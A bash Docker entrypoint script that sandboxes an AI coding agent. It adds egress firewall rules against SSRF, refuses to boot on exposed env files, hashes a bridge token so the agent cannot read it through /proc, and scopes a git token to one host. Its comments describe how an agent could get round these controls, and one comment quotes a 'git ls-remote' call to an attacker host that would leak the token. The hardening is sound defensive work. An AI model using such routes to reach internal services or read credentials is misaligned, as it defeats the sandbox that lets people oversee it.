#!/bin/bash
#
# Adapted from /home/kalen/project-seal-automate/docker/entrypoint.sh. The
# reasoning in the comments is theirs and worth keeping intact — both of these
# behaviours are easy to "simplify" into uselessness.
set -euo pipefail

# Optional egress hardening: blocks NEW outbound connections to private and
# link-local ranges, so a page that tricks the agent into requesting an internal
# URL (SSRF) cannot reach the host LAN, other containers, or a cloud metadata
# endpoint (169.254.169.254).
#
# Off unless asked, because it needs privileges the image does not otherwise
# request. compose.yml turns it on and grants NET_ADMIN + NET_RAW; drop either
# cap and this logs a warning and continues rather than failing the boot.
#
# Prefer host-level filtering (rules on the host's DOCKER-USER iptables chain)
# where you can: those cannot be undone from inside the container, whereas these
# exist only as long as nothing in here with NET_ADMIN removes them.
if [ "${ENABLE_EGRESS_FILTER:-0}" = "1" ]; then
    if iptables -L >/dev/null 2>&1; then
        # This rule is why the bridge stays reachable. A published port is
        # DNATed in from the Docker bridge gateway, which lives inside
        # 172.16.0.0/12 — so without accepting replies on already-established
        # connections first, every response the bridge writes would be dropped
        # by the rules below and the chat would hang with no explanation.
        # SSRF protection is unaffected: only NEW outbound connections to
        # private ranges are blocked, never answers to inbound ones.
        iptables -A OUTPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
        # 100.64.0.0/10 is CGNAT — where Tailscale lives, and a very common way
        # a host reaches internal services. Omitting it left a hole the size of
        # an entire private network.
        for cidr in 10.0.0.0/8 172.16.0.0/12 192.168.0.0/16 169.254.0.0/16 100.64.0.0/10; do
            iptables -A OUTPUT -d "$cidr" -j DROP
        done

        # Stop the agent reaching the bridge itself. Not a blanket 127.0.0.0/8
        # DROP: Chrome's DevTools Protocol is loopback and that would break the
        # browser MCP. Matching the port covers loopback *and* the container's
        # own address, which a loopback-only rule would miss entirely.
        #
        # Scoped by uid so the compose healthcheck — which runs as root and
        # connects to this same port — keeps working.
        agent_uid="$(id -u "${SANDBOX_USER:-agent}" 2>/dev/null || echo "")"
        if [ -n "$agent_uid" ]; then
            iptables -A OUTPUT -p tcp --dport "${BRIDGE_PORT:-4870}" \
                -m owner --uid-owner "$agent_uid" -j DROP 2>/dev/null \
                || echo "[entrypoint] could not add the bridge-port rule (xt_owner missing?)" >&2
        fi

        # IPv6, mirrored. Latent while the container has no global v6 address,
        # but on a v6-enabled host an IPv4-only filter is simply bypassed.
        if ip6tables -L >/dev/null 2>&1; then
            ip6tables -A OUTPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
            for cidr in fc00::/7 fe80::/10; do
                ip6tables -A OUTPUT -d "$cidr" -j DROP
            done
            if [ -n "$agent_uid" ]; then
                ip6tables -A OUTPUT -p tcp --dport "${BRIDGE_PORT:-4870}" \
                    -m owner --uid-owner "$agent_uid" -j DROP 2>/dev/null || true
            fi
        else
            echo "[entrypoint] ip6tables unavailable — IPv6 egress is unfiltered" >&2
        fi

        echo "[entrypoint] egress filter active: private, link-local, CGNAT, bridge port" >&2
    else
        echo "[entrypoint] ENABLE_EGRESS_FILTER=1 but iptables unavailable (missing --cap-add=NET_ADMIN/NET_RAW?) — skipping" >&2
    fi
fi

# Refuse to start if the repo mount still exposes a secret-bearing env file.
#
# compose.repo.yml masks the `.env*` family by enumerating each filename, but
# .gitignore ignores them by wildcard — so a new variant is secret, untracked,
# and unmasked all at once, with nothing to notice. This turns that silent leak
# into a container that will not boot, which is the only version of this anyone
# would actually catch.
#
# The glob below is TOP-LEVEL ONLY, and deliberately so — do not "fix" it into
# a recursive check. In design mode /workspace/app holds a cloned repo whose
# .env* files are supposed to be agent-visible (the agent runs that repo's dev
# server); a recursive check would refuse to boot on any legitimately
# env-carrying clone. The invariant guarded here is "project-seal's own env
# files never reach the agent", and those only ever sit at the top of the
# mount.
repo_dir="${BRIDGE_REPO_DIR:-/workspace}"
if [ -d "$repo_dir" ]; then
    leaked=""
    for f in "$repo_dir"/.env*; do
        [ -s "$f" ] && leaked="$leaked $f"
    done
    if [ -n "$leaked" ]; then
        echo "[entrypoint] REFUSING TO START — unmasked env file(s) in the repo mount:$leaked" >&2
        echo "[entrypoint] add '- /dev/null:<path>:ro' to compose.yml for each, then recreate." >&2
        exit 1
    fi
fi

# Replace the bridge token with its digest before anything unprivileged starts.
#
# The bridge and the agent run as the same uid, so the agent can read the
# bridge's /proc/<pid>/environ — and a plaintext token there is a complete
# bypass of the host's mutex, allowlist and route checks. Deleting the variable
# from inside Node does NOT help: /proc/<pid>/environ reports the environment
# block as it was at execve, and unsetenv never rewrites it. This was verified,
# not assumed; the probe in scripts/verify/bridge.test.mjs is what caught it.
#
# Scrubbing has to happen before the exec that starts the bridge, which is here.
# The digest is not a bearer credential: what arrives on the wire is hashed
# before comparison, so knowing the digest does not let anyone authenticate.
if [ -n "${BRIDGE_TOKEN:-}" ]; then
    BRIDGE_TOKEN_SHA256="$(printf '%s' "$BRIDGE_TOKEN" | sha256sum | cut -d' ' -f1)"
    export BRIDGE_TOKEN_SHA256
    unset BRIDGE_TOKEN
fi

SANDBOX_USER="${SANDBOX_USER:-agent}"

# gosu can only drop privileges from root. If the container was started with
# --user already set, we are where we wanted to end up — just run the command.
if [ "$(id -u)" = "0" ]; then
    if ! home="$(getent passwd "$SANDBOX_USER" | cut -d: -f6)" || [ -z "$home" ]; then
        echo "[entrypoint] no such user: $SANDBOX_USER" >&2
        exit 1
    fi

    # A named volume mounted at /home/agent arrives owned by root, because
    # Docker only copies image ownership into an EMPTY volume and the mount
    # point itself is created by the daemon. Without this the container's
    # `claude login` cannot write, which surfaces much later as an auth failure
    # rather than a permissions one.
    chown "$SANDBOX_USER" "$home" 2>/dev/null || true

    # Same problem, design mode's clone volume: it has no image directory to
    # inherit ownership from (unlike /work), so an empty seal-claude-design-app
    # volume arrives root-owned and `git clone` into it fails as the agent.
    if [ -d /workspace/app ]; then
        chown "$SANDBOX_USER" /workspace/app 2>/dev/null || true
    fi

    # gosu does not set HOME, and the image deliberately doesn't either, so a
    # process started here would inherit root's. Everything that persists — the
    # claude login, session transcripts — is addressed relative to HOME.
    export HOME="$home"

    # Design mode: the agent commits and (optionally) pushes in /workspace/app,
    # so it needs a commit identity and — when a PAT is provided — credentials.
    #
    # All of it goes in a file THIS SCRIPT OWNS COMPLETELY, pulled in by a
    # single include line, rather than straight into ~/.gitconfig. Two reasons,
    # both of which the obvious `git config --global` version got wrong:
    #
    #   1. It is removed when the container next boots in chat mode.
    #      ~/.gitconfig sits on the agent-home volume and outlives the
    #      container, so config written by a design boot used to survive into a
    #      chat boot: a credential helper that answered every auth prompt with
    #      an empty password (a confusing 401 loop rather than a clean
    #      prompts-disabled failure), a commit identity nobody asked for, and a
    #      safe.directory entry that gained a duplicate on every design boot.
    #      A missing include path is silently ignored by git, so deleting the
    #      file is a complete uninstall.
    #
    #   2. It scopes the PAT to ONE host. A global credential.helper is offered
    #      to ANY https server that issues an auth challenge, so a typo'd or
    #      attacker-supplied clone URL — or a stray
    #      `git ls-remote https://attacker.example/x.git` — would have git hand
    #      DESIGN_GIT_TOKEN straight to it, with the agent never needing to read
    #      the variable at all. Scoped, git does not invoke the helper for any
    #      other host. Verified both directions before this was written.
    #
    # The token itself is still never written to disk: the helper is a shell
    # snippet that reads DESIGN_GIT_TOKEN from the environment when git runs
    # it. Its readability BY THE AGENT is deliberate — the agent is the one
    # pushing, and it shares a uid with the bridge regardless (see the
    # BRIDGE_TOKEN digest dance above for the variable this does not apply to).
    design_gitconfig="$home/.gitconfig-design"
    rm -f "$design_gitconfig"

    # Clean up config an EARLIER version of this script wrote straight into
    # ~/.gitconfig, which lives on a volume and so outlives every container.
    # Without this, a machine that ever ran that version keeps a credential
    # helper answering with an empty password (a 401 loop in place of a clean
    # prompts-disabled failure) and a safe.directory entry that gained a
    # duplicate per boot — the file above only governs what THIS version adds.
    #
    # `--unset-all <name> <value-regex>` touches only values this project
    # provably authored: the helper by the variable it interpolates, the path
    # by the exact clone directory, the identity by the defaults that shipped.
    # Anything a human set by hand does not match and stays. Exit 5 ("nothing
    # to unset") is the normal case, hence the `|| true`.
    legacy_unset() {
        gosu "$SANDBOX_USER" env HOME="$home" \
            git config --global --unset-all "$1" "$2" 2>/dev/null || true
    }
    legacy_unset credential.helper 'DESIGN_GIT_TOKEN'
    legacy_unset safe.directory '^/workspace/app$'
    legacy_unset user.name '^Seal Design Agent$'
    legacy_unset user.email '^seal-agent@localhost$'

    if [ "${ENABLE_DESIGN:-0}" = "1" ]; then
        {
            printf '[user]\n\tname = %s\n\temail = %s\n' \
                "${DESIGN_GIT_NAME:-Seal Design Agent}" \
                "${DESIGN_GIT_EMAIL:-seal-agent@localhost}"
            # Covers a clone volume whose ownership predates the chown above,
            # or a working copy left by a differently-numbered uid.
            printf '[safe]\n\tdirectory = /workspace/app\n'
            if [ -n "${DESIGN_GIT_TOKEN:-}" ]; then
                printf '[credential "https://%s"]\n' "${DESIGN_GIT_HOST:-github.com}"
                printf '\thelper = "!f(){ echo username=x-access-token; echo \\"password=$DESIGN_GIT_TOKEN\\"; };f"\n'
            fi
        } > "$design_gitconfig"
        chown "$SANDBOX_USER" "$design_gitconfig" 2>/dev/null || true

        # --replace-all, so this stays exactly one line no matter how many
        # times the container is recreated.
        gosu "$SANDBOX_USER" env HOME="$home" \
            git config --global --replace-all include.path "$design_gitconfig" || true
    fi

    exec gosu "$SANDBOX_USER" "$@"
fi

exec "$@"
